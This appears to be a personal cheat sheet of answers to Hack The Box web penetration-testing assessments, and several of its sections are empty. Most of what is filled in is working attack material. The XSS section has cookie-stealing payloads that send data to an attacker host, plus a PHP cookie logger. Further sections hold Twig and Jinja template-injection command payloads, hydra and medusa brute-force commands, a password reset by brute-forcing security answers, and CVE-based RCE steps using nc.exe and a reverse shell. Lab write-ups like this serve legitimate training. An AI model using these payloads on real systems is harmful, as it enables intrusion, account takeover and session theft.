
## HTB Web Pentester Skills Assessments  

- [Info gathering](#info-gathering) 
- [Web proxies](#web-proxies) 
- [Fuzzing](#fuzzing) 
- [Brute forcing](#brute-forcing) 
- [XSS](#xss) 
- [SQLi](#sqli) 
- [Command injection](#command-injection) 
- [File uploads](#file-uploads) 
- [File inclusion](#file-inclusion) 
- [Web attacks](#web-attacks) 
- [Server-side attacks](#server-side-attacks) 
- [Authentication](#authentication) 
- [API attacks](#api-attacks) 
- [Common applications](#common-applications) 

---- 

### Web proxies 

- Q1 use browser dev tools to re-enable button. 
- Q2 pass cookie to CyberChef. 
- Q3 md5 hash missing last char, iterate GET reqs with cookie{{char}} in header. 
- Q4 use Metasploit 'auxiliary/scanner/http/coldfusion_locale_traversal' thru Burp proxy to cap URL. 

---- 

### Info gathering 

- Q1 Run `whois inlanefreight.com` 
- Q2 Add target to /etc/hosts and run `whatweb http://{{TARGET}}` to discover nginx. 
- Q3 Run `gobuster vhost -u http://{{TARGET}} -w top-subdomains.txt --append-domain` to discover vhosts, then open robots.txt 
- Q4 Download and run `python3 ReconSpider.py http://dev.{{TARGET}}` to discover emails 
- Q5 Look for API key in same output as for Q4. 

---- 

### Fuzzing 

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://{{IP}}/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion 
ffuf -u http://{{IP}}/admin/panel.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "accessID=FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -v -fs 58 
ffuf -u http://{{IP}}/admin/panel.php?accessID=FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200 -v -fs 58 
echo "{{IP}} fuzzing_fun.htb" | sudo tee -a /etc/hosts
echo "{{IP}} hidden.fuzzing_fun.htb" | sudo tee -a /etc/hosts
ffuf -u http://fuzzing_fun.htb:39091 -H "Host: FUZZ.fuzzing_fun.htb:39091" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 403,404
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://hidden.fuzzing_fun.htb:39091/godeep/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion
```

---- 

### XSS 

Standard XSS tests to try: 
```html
<script>alert(document.cookie)</script>
<img src="" onerror=alert(window.origin)>
<script>document.body.style.background = "#141d2b"</script>

document.location='http://OUR_IP/index.php?c='+document.cookie;
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Set up netcat + php server then try: 
```php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
// Input in form: "><script src=http://{{LHOST}}/script.js></script> 
```

---- 

### SQLi 



---- 

### Command injection 



---- 

### File uploads 



---- 

### Server side attacks 

```bash 
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -u {{IP}} -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1/FUZZ.php" -fr "Server at 127.0.0.1 Port 80" # Check pages 
ffuf -w ./numbers.txt -u {{IP}}/ -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1:FUZZ" -fr "Couldn't connect to server" # Check ports 
```

In burp | browser = `api=http://truckapi.htb/?id%3D{{['cat${IFS}/flag.txt']|filter('system')}}` for Twig 

Or `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` for Jinja 

---- 

### Brute forcing 

[1] Website with http basic auth 
- `hydra -L users.txt -P passwords.txt {{IP}} -s {{PORT}} http-get /` 

[2] SSH and FTP - first brute force ssh and browse around to discover username 
- Gen username variations then `medusa -h 127.0.0.1 -U users.txt -P passwords.txt -M ftp -t 5` 

---- 

### Authentication 

```bash
grep '[[:upper:]]' rockyou.txt | grep '[[:lower:]]' | grep '[[:digit:]]' | grep -E '.{12}' > sa.txt
ffuf -w /opt/useful/seclists/Usernames/xato-net-10-million-usernames.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username=FUZZ&password=invalid" -fr "Unknown username or password."
ffuf -w ./sa.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username={{USERNAME}}&password=FUZZ" -fr "Invalid credentials."
# OTP fuzzing is a red herring. 
```

At OTP page force open /profile.php then use Burp to change *302 Found* => **200 OK**. 

---- 

### Web attacks 



---- 

### File inclusion 



---- 

### API attacks 

First log in and call `GET /api/v2/suppliers` to get list of emails. 
Observe that `{{API}}/security-question-answers` only asks for email & colour. 

```bash
ffuf -u 'http://{{IP}}/{{API}}/security-question-answers' -X 'POST' -H 'accept: application/json' -H 'Content-Type: application/json' -d '{
  "SupplierEmail": "EMAIL",
  "SecurityQuestionAnswer": "COLOUR",
  "NewPassword": "P@ssword1234"
}' -w colors.txt:COLOUR -w emails.txt:EMAIL -ic -fr 'false'
# This also updates the password. 
```

Next log in as found user and observe that `PATCH /api/v2/suppliers/current-user/cv` allows "file:///flag.txt" in URI field. 

Finally call `GET /api/v2/suppliers/current-user/cv` to get the flag in base64. 

---- 

### Common applications 

[1] Enumerate to see Tomcat v9.0.0.M1 
- `ffuf -w /usr/share/wordlists/dirb/common.txt -u http://{{IP}}/cgi/FUZZ.bat` 
- Host nc.exe on attacker box then run CVE-2019-0232.py to get RCE. 

[2] Enumerate to find GitLab & Nagios on other vhosts 
- Browse git repos to find creds for Nagios (in postgres db creation) 
- Use CVE-2018-15708 to get RCE or browse to 'core config manager' to get run rev shell. 

[3] Not actually a web app - decompile MultimasterAPI.dll to get password. 

---- 

